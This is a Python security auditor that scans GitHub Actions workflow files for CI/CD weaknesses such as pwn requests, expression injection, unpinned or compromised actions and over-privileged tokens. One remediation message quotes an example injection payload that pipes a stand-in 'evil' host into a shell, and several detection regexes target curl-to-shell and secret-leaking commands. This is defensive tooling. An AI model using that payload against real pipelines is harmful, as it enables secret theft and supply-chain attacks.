"""
GitHub Actions Workflow Security Auditor
========================================
Static analysis of .github/workflows/*.yml for the CI/CD weaknesses that
attackers actually exploit: "pwn requests", script injection, mutable
third-party actions, over-privileged GITHUB_TOKENs and exposed runners.

Why this tool exists (security reasoning):
  CI pipelines hold the keys to production (cloud credentials, signing keys,
  package-publishing tokens) and they execute code from pull requests. Recent
  incidents show the pattern:
    - tj-actions/changed-files (CVE-2025-30066, March 2025): a compromised
      tag rewrote every version to dump secrets into logs of ~23k repos;
      only workflows pinned to a commit SHA were safe.
    - The 2025 "Shai-Hulud" npm worm and Ultralytics (Dec 2024) attacks
      abused pull_request_target + cache poisoning / injection to publish
      malicious releases.
  Every check below maps to one of those attack paths.

Checks:
  GHA-PWN-REQUEST     pull_request_target/workflow_run that checks out PR code
  GHA-INJECTION       ${{ github.event.* }} attacker-controlled text in run:/script:
  GHA-ENV-INJECTION   untrusted text written to $GITHUB_ENV / $GITHUB_OUTPUT / $GITHUB_PATH
  GHA-UNPINNED        third-party action not pinned to a full commit SHA
  GHA-KNOWN-BAD       action with a published compromise, not SHA-pinned
  GHA-PERMS-MISSING   no top-level `permissions:` (token may default to read/write)
  GHA-PERMS-WRITE-ALL `permissions: write-all`
  GHA-SELF-HOSTED     self-hosted runner reachable from fork PRs
  GHA-UNSECURE-CMDS   ACTIONS_ALLOW_UNSECURE_COMMANDS enabled
  GHA-PERSIST-CREDS   actions/checkout without persist-credentials: false
  GHA-SECRET-ECHO     secret interpolated directly into a shell command
  GHA-SECRETS-INHERIT reusable workflow called with secrets: inherit
  GHA-CACHE-PRT       cache used in a pull_request_target workflow (cache poisoning)
  GHA-CURL-BASH       remote script piped into a shell

Usage:
  python gha_auditor.py --path .                       # repo root (finds .github/workflows)
  python gha_auditor.py --path .github/workflows/ci.yml
  python gha_auditor.py --path . --fail-on HIGH --sarif gha.sarif

Requires PyYAML (pip install pyyaml) - GitHub workflows are YAML, so this
tool cannot run without a YAML parser.

Limitations:
  - Static only: composite actions and reusable workflows in other repos
    are not fetched and analysed.
  - Expression analysis is pattern-based; data that flows through env vars
    or step outputs before reaching `run:` is only partially tracked.
  - Org/repo settings (default token permissions, fork-PR approval policy,
    environment protection rules) are invisible to a file scanner.
"""

from __future__ import annotations

import argparse
import json
import os
import re
import sys
from dataclasses import dataclass, asdict
from typing import Any, Dict, Iterable, List, Optional

try:
    import yaml  # type: ignore
except ImportError:
    yaml = None

SEV_RANK = {"CRITICAL": 4, "HIGH": 3, "MEDIUM": 2, "LOW": 1}

# Expressions an outside contributor fully controls. Source: GitHub Security
# Lab "untrusted input" list.
UNTRUSTED_RE = re.compile(
    r"\$\{\{\s*[^}]*?("
    r"github\.event\.(?:issue\.title|issue\.body|pull_request\.title|pull_request\.body"
    r"|comment\.body|review\.body|review_comment\.body|pages\.[^}]*?\.page_name"
    r"|commits\.[^}]*?\.(?:message|author\.email|author\.name)|head_commit\.(?:message|author\.email|author\.name)"
    r"|pull_request\.head\.(?:ref|label|repo\.default_branch)|workflow_run\.head_branch"
    r"|workflow_run\.head_commit\.message|discussion\.(?:title|body)|release\.(?:name|body)"
    r"|inputs\.[\w-]+)"
    r"|github\.head_ref"
    r")[^}]*\}\}")
PR_CODE_REF_RE = re.compile(
    r"github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/"
    r"|github\.event\.workflow_run\.head_(?:sha|branch)")
SHA_RE = re.compile(r"@[0-9a-f]{40}$")
# Actions with published supply-chain compromises (not SHA-pinned => exposed).
KNOWN_COMPROMISED = {
    "tj-actions/changed-files": "CVE-2025-30066 (tag rewrite, secrets dumped to logs, Mar 2025)",
    "reviewdog/action-setup": "CVE-2025-30154 (compromised v1 tag, Mar 2025)",
    "tj-actions/eslint-changed-files": "uses compromised tj-actions/changed-files",
}
TRUSTED_OWNERS = {"actions", "github"}


@dataclass
class Finding:
    check_id: str
    severity: str
    file: str
    line: int
    job: str
    message: str
    remediation: str


def _line(text: str, needle: str, start: int = 0) -> int:
    i = text.find(needle, start)
    return text.count("\n", 0, i) + 1 if i >= 0 else 1


def _triggers(doc: dict) -> Dict[str, Any]:
    # PyYAML (YAML 1.1) parses the bare key `on` as boolean True.
    on = doc.get("on", doc.get(True))
    if isinstance(on, str):
        return {on: None}
    if isinstance(on, list):
        return {t: None for t in on}
    return on or {}


def audit_workflow(path: str, text: str) -> List[Finding]:
    out: List[Finding] = []
    try:
        doc = yaml.safe_load(text)
    except yaml.YAMLError as exc:
        return [Finding("GHA-PARSE", "LOW", path, 1, "-", f"YAML parse error: {exc}", "Fix syntax")]
    if not isinstance(doc, dict):
        return out

    def add(cid: str, sev: str, needle: str, job: str, msg: str, fix: str) -> None:
        out.append(Finding(cid, sev, path, _line(text, needle) if needle else 1, job, msg, fix))

    trig = _triggers(doc)
    privileged_trigger = any(t in trig for t in ("pull_request_target", "workflow_run",
                                                 "issue_comment"))
    fork_reachable = privileged_trigger or "pull_request" in trig

    top_perms = doc.get("permissions")
    if top_perms is None:
        add("GHA-PERMS-MISSING", "MEDIUM", "", "-",
            "No top-level permissions block",
            "Add `permissions: contents: read` at the top and grant writes per job. "
            "Repos created before Feb 2023 default the token to read/write.")
    elif top_perms == "write-all":
        add("GHA-PERMS-WRITE-ALL", "HIGH", "write-all", "-", "permissions: write-all",
            "Grant only the scopes each job needs.")

    env_top = doc.get("env") or {}
    if str(env_top.get("ACTIONS_ALLOW_UNSECURE_COMMANDS", "")).lower() == "true":
        add("GHA-UNSECURE-CMDS", "HIGH", "ACTIONS_ALLOW_UNSECURE_COMMANDS", "-",
            "Deprecated set-env/add-path commands re-enabled",
            "Remove it; these commands allow log-based environment injection.")

    for job_id, job in (doc.get("jobs") or {}).items():
        if not isinstance(job, dict):
            continue
        if job.get("permissions") == "write-all":
            add("GHA-PERMS-WRITE-ALL", "HIGH", "write-all", job_id, "Job permissions: write-all",
                "Grant only the scopes this job needs.")
        runs_on = job.get("runs-on")
        labels = runs_on if isinstance(runs_on, list) else [runs_on]
        if any("self-hosted" in str(lbl) for lbl in labels) and fork_reachable:
            add("GHA-SELF-HOSTED", "HIGH", "self-hosted", job_id,
                "Self-hosted runner on a workflow triggered by pull requests",
                "Fork PRs can run code on your runner (persistent foothold in your network). "
                "Use ephemeral GitHub-hosted runners for PR jobs.")
        uses_job = job.get("uses")
        if uses_job and job.get("secrets") == "inherit":
            add("GHA-SECRETS-INHERIT", "LOW", "secrets: inherit", job_id,
                f"Reusable workflow {uses_job} receives all secrets",
                "Pass only the secrets the called workflow needs.")
        if uses_job and "/" in uses_job and not uses_job.startswith("./") and \
                not SHA_RE.search(uses_job):
            add("GHA-UNPINNED", "MEDIUM", uses_job, job_id,
                f"Reusable workflow '{uses_job}' not pinned to a commit SHA",
                "Pin to a full 40-character SHA.")

        checks_out_pr = False
        for step in job.get("steps") or []:
            if not isinstance(step, dict):
                continue
            uses = str(step.get("uses", ""))
            with_ = step.get("with") or {}
            if uses:
                name = uses.split("@")[0]
                owner = name.split("/")[0]
                if not uses.startswith(("./", "docker://")):
                    if name in KNOWN_COMPROMISED and not SHA_RE.search(uses):
                        add("GHA-KNOWN-BAD", "HIGH", uses, job_id,
                            f"{name}: {KNOWN_COMPROMISED[name]}",
                            "Pin to an audited SHA or replace the action; rotate secrets if the "
                            "workflow ran during the incident window.")
                    elif not SHA_RE.search(uses):
                        sev = "LOW" if owner in TRUSTED_OWNERS else "MEDIUM"
                        add("GHA-UNPINNED", sev, uses, job_id,
                            f"Action '{uses}' pinned to a mutable tag/branch",
                            "Pin to a full commit SHA (`uses: owner/repo@<sha> # v1.2.3`); "
                            "tags can be moved by whoever controls the repo.")
                if name == "actions/checkout":
                    ref = str(with_.get("ref", ""))
                    if privileged_trigger and PR_CODE_REF_RE.search(ref):
                        checks_out_pr = True
                        add("GHA-PWN-REQUEST", "CRITICAL", ref or "actions/checkout", job_id,
                            "Privileged trigger checks out untrusted PR code",
                            "pull_request_target/workflow_run run with secrets and a write "
                            "token; building PR code there lets any fork steal them. Use "
                            "`pull_request` for untrusted code, or split into an unprivileged "
                            "build + privileged comment job exchanging artifacts.")
                    if str(with_.get("persist-credentials", "true")).lower() != "false":
                        add("GHA-PERSIST-CREDS", "LOW", uses, job_id,
                            "checkout leaves the GITHUB_TOKEN in .git/config",
                            "Set `persist-credentials: false` so later steps/artifacts can't "
                            "leak it (ArtiPACKED research, 2024).")
                if name in ("actions/cache", "actions/setup-node", "actions/setup-python") and \
                        "pull_request_target" in trig and \
                        (name == "actions/cache" or with_.get("cache")):
                    add("GHA-CACHE-PRT", "MEDIUM", uses, job_id,
                        "Cache in a pull_request_target workflow",
                        "PR-controlled content can poison caches later restored by release "
                        "workflows (Ultralytics, Dec 2024). Don't cache in privileged triggers.")
                if name == "actions/github-script":
                    script = str(with_.get("script", ""))
                    for m in UNTRUSTED_RE.finditer(script):
                        add("GHA-INJECTION", "HIGH", m.group(0), job_id,
                            f"Untrusted '{m.group(1)}' interpolated into github-script",
                            "Pass via env/with and read it as data (process.env.X).")
            run = str(step.get("run", ""))
            if run:
                for m in UNTRUSTED_RE.finditer(run):
                    sev = "CRITICAL" if privileged_trigger else "HIGH"
                    add("GHA-INJECTION", sev, m.group(0), job_id,
                        f"Untrusted '{m.group(1)}' interpolated into a shell script",
                        "Expressions are substituted *before* the shell runs, so a PR title "
                        "like `\"; curl evil|sh;#` executes. Move it to `env:` and use \"$VAR\".")
                    line_start = run.rfind("\n", 0, m.start()) + 1
                    line_end = run.find("\n", m.end())
                    this_line = run[line_start:line_end if line_end >= 0 else None]
                    if re.search(r"GITHUB_(ENV|OUTPUT|PATH)", this_line):
                        add("GHA-ENV-INJECTION", "HIGH", m.group(0), job_id,
                            "Untrusted data written to GITHUB_ENV/OUTPUT/PATH",
                            "Attackers can set LD_PRELOAD/NODE_OPTIONS for later steps. "
                            "Validate or use a random heredoc delimiter.")
                for m in re.finditer(r"\$\{\{\s*secrets\.[\w]+\s*\}\}", run):
                    if re.search(r"(echo|printf|curl|wget)[^\n]*" + re.escape(m.group(0)), run):
                        add("GHA-SECRET-ECHO", "MEDIUM", m.group(0), job_id,
                            f"{m.group(0)} placed directly on a command line",
                            "Pass secrets via env:; command lines appear in process listings "
                            "and masking fails on transformed values.")
                        break
                if re.search(r"(curl|wget)[^\n|]*\|\s*(sudo\s+)?(ba|z)?sh\b", run):
                    add("GHA-CURL-BASH", "LOW", "| ", job_id, "Remote script piped to shell",
                        "Download, verify checksum, then run.")
                if checks_out_pr and re.search(r"\b(npm|yarn|pnpm)\s+(install|ci|run)|pip install"
                                               r"|make\b|\./|mvn |gradle", run):
                    add("GHA-PWN-REQUEST", "CRITICAL", run.strip().splitlines()[0][:40], job_id,
                        "PR code is built/executed in a privileged context",
                        "Install/build scripts from the PR run with your secrets.")
            step_env = step.get("env") or {}
            if str(step_env.get("ACTIONS_ALLOW_UNSECURE_COMMANDS", "")).lower() == "true":
                add("GHA-UNSECURE-CMDS", "HIGH", "ACTIONS_ALLOW_UNSECURE_COMMANDS", job_id,
                    "Deprecated set-env/add-path commands re-enabled", "Remove it.")

    # collapse exact duplicates
    seen, uniq = set(), []
    for f in out:
        k = (f.check_id, f.line, f.job, f.message)
        if k not in seen:
            seen.add(k)
            uniq.append(f)
    return uniq


def find_workflows(root: str) -> Iterable[str]:
    if os.path.isfile(root):
        yield root
        return
    wf = os.path.join(root, ".github", "workflows")
    base = wf if os.path.isdir(wf) else root
    for dp, _, fns in os.walk(base):
        for fn in fns:
            if fn.endswith((".yml", ".yaml")):
                yield os.path.join(dp, fn)


def main() -> int:
    ap = argparse.ArgumentParser(description="Audit GitHub Actions workflows for CI/CD risks")
    ap.add_argument("--path", default=".")
    ap.add_argument("--fail-on", default="HIGH", choices=list(SEV_RANK))
    ap.add_argument("--min-severity", default="LOW", choices=list(SEV_RANK))
    ap.add_argument("--output-json")
    ap.add_argument("--sarif")
    args = ap.parse_args()
    if yaml is None:
        print("PyYAML is required: pip install pyyaml")
        return 2

    findings: List[Finding] = []
    files = list(find_workflows(args.path))
    for p in files:
        with open(p, encoding="utf-8", errors="replace") as fh:
            text = fh.read()
        rel = os.path.relpath(p, args.path) if os.path.isdir(args.path) else p
        findings += audit_workflow(rel.replace("\\", "/"), text)
    findings = [f for f in findings if SEV_RANK[f.severity] >= SEV_RANK[args.min_severity]]
    findings.sort(key=lambda f: (-SEV_RANK[f.severity], f.file, f.line))

    counts: Dict[str, int] = {}
    for f in findings:
        counts[f.severity] = counts.get(f.severity, 0) + 1
    print("=== GitHub Actions Security Auditor ===")
    print(f"  Workflows: {len(files)}   Findings: {len(findings)} {counts}\n")
    for f in findings:
        print(f"  [{f.severity}] {f.check_id}  {f.file}:{f.line}  (job: {f.job})")
        print(f"      {f.message}")
        print(f"      fix: {f.remediation}")
    if args.output_json:
        with open(args.output_json, "w", encoding="utf-8") as fh:
            json.dump([asdict(f) for f in findings], fh, indent=2)
    if args.sarif:
        lvl = {"CRITICAL": "error", "HIGH": "error", "MEDIUM": "warning", "LOW": "note"}
        sarif = {"$schema": "https://json.schemastore.org/sarif-2.1.0.json", "version": "2.1.0",
                 "runs": [{"tool": {"driver": {"name": "gha-auditor"}},
                           "results": [{"ruleId": f.check_id, "level": lvl[f.severity],
                                        "message": {"text": f"{f.message}. Fix: {f.remediation}"},
                                        "locations": [{"physicalLocation": {
                                            "artifactLocation": {"uri": f.file},
                                            "region": {"startLine": f.line}}}]}
                                       for f in findings]}]}
        with open(args.sarif, "w", encoding="utf-8") as fh:
            json.dump(sarif, fh, indent=2)
    return 1 if any(SEV_RANK[f.severity] >= SEV_RANK[args.fail_on] for f in findings) else 0


if __name__ == "__main__":
    sys.exit(main())
